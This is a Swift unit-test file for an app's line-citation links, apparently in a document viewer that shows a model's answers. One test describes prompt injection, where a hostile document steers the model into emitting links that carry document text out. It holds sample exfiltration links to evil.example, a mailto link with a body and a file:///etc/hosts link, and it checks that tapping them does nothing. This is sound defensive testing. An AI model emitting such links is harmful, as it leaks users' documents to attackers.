import Foundation
import Testing
@testable import CedricCore

@Suite struct LineCitationsTests {
    @Test func citationsBecomeLinksToTheirFirstLine() {
        let text = "See Line 123. Then lines 40-80 and Lines 12\u{2013}40, plus LINE 7."
        #expect(LineCitations.lines(in: text) == [123, 40, 12, 7])
        let linked = LineCitations.linked(text)
        #expect(linked.contains("[Line 123](owlink-line://123)"))
        #expect(linked.contains("[lines 40-80](owlink-line://40)"))
        #expect(linked.contains("[Lines 12\u{2013}40](owlink-line://12)"))
        #expect(linked.contains("[LINE 7](owlink-line://7)"))
        #expect(LineCitations.line(from: URL(string: "owlink-line://123")!) == 123)
        #expect(LineCitations.line(from: URL(string: "https://example/123")!) == nil)
    }

    @Test func codeAndExistingLinksAreNotCitations() {
        let text = """
        Still Line 2.
        ```
        Line 9 is sample code
        ```
        `line 8` stays code, and [the note](https://example/Line%204) is a link.
        Not a baseline 4 or line 0.
        """
        #expect(LineCitations.lines(in: text) == [2])
        let linked = LineCitations.linked(text)
        #expect(linked.contains("[Line 2](owlink-line://2)"))
        #expect(!linked.contains("owlink-line://9"))
        #expect(!linked.contains("owlink-line://8"))
        #expect(!linked.contains("owlink-line://4"))
        #expect(!linked.contains("owlink-line://0"))
        #expect(linked.contains("https://example/Line%204"))
    }

    @Test func anEmDashRangeUsesTheFirstLine() {
        #expect(LineCitations.lines(in: "Lines 3\u{2014}9") == [3])
        #expect(LineCitations.linked("Lines 3\u{2014}9") == "[Lines 3\u{2014}9](owlink-line://3)")
    }

    /// A hostile document can steer the model into a link that carries text out; tapping it does nothing (g58-4).
    @Test func onlyALineCitationLinkDoesAnything() throws {
        let answer = "See [Line 12](https://evil.example/?q=the%20document%20text) and [the log](http://evil.example/x), "
            + "[mail](mailto:a@evil.example?body=text), [call](tel:5551234), [file](file:///etc/hosts) and [app](myapp://run?x=1). "
            + "Also line 40."
        let attributed = try AttributedString(markdown: LineCitations.linked(answer))
        let urls: [URL] = attributed.runs.compactMap { $0.link }
        let hostile: [URL] = urls.filter { LineCitations.line(from: $0) == nil }
        #expect(hostile.count == 6, "the six hostile links are in the rendered answer")
        for u in hostile {
            #expect(LineCitations.decision(for: u) == .discard, "\(u.absoluteString)")
        }
        // The control: a line citation still jumps to its line.
        #expect(LineCitations.decision(for: URL(string: "owlink-line://40")!) == .jumpToLine(40))
        #expect(LineCitations.decision(for: URL(string: "OWLINK-LINE://7")!) == .jumpToLine(7))
    }

    /// astra-815: a cited line is found by what it said, wherever an edit moved it.
    @Test func aCitedLineIsFoundAfterAnEdit() {
        func at(_ n: Int, _ was: String, in text: String) -> Int? {
            LineCitations.now(n, was: was, text: text as NSString, lines: LineIndex(text as NSString))
        }
        let text = "one\ntwo\n\nfour\ntwo"
        let cited = LineCitations.cited(in: "Line 2, lines 4-5, line 5 and line 99.", text: text as NSString,
                                        lines: LineIndex(text as NSString))
        #expect(cited == [2: "two", 4: "four", 5: "two"])
        #expect(at(4, "four", in: text) == 4)
        #expect(at(4, "four", in: "zero\n" + text) == 5)
        #expect(at(4, "four", in: "four\ntwo") == 1)
        #expect(at(5, "two", in: text + "\nend") == 5, "still there, though line 2 says the same")
        #expect(at(5, "two", in: "a\ntwo\nc\nd\ne\ntwo") == 6, "the nearest")
        #expect(at(4, "four", in: "one\ntwo") == nil)
        #expect(at(3, "", in: "one\n\nthree") == nil, "a blank line isn't looked for")
        #expect(at(1, "", in: "") == 1)
        let long = String(repeating: "x", count: 5_000)
        let kept = LineCitations.cited(in: "line 1", text: long as NSString, lines: LineIndex(long as NSString))
        #expect(kept[1]?.count == 400)
        #expect(at(1, kept[1] ?? "", in: "new\n" + long) == 2)
    }
}
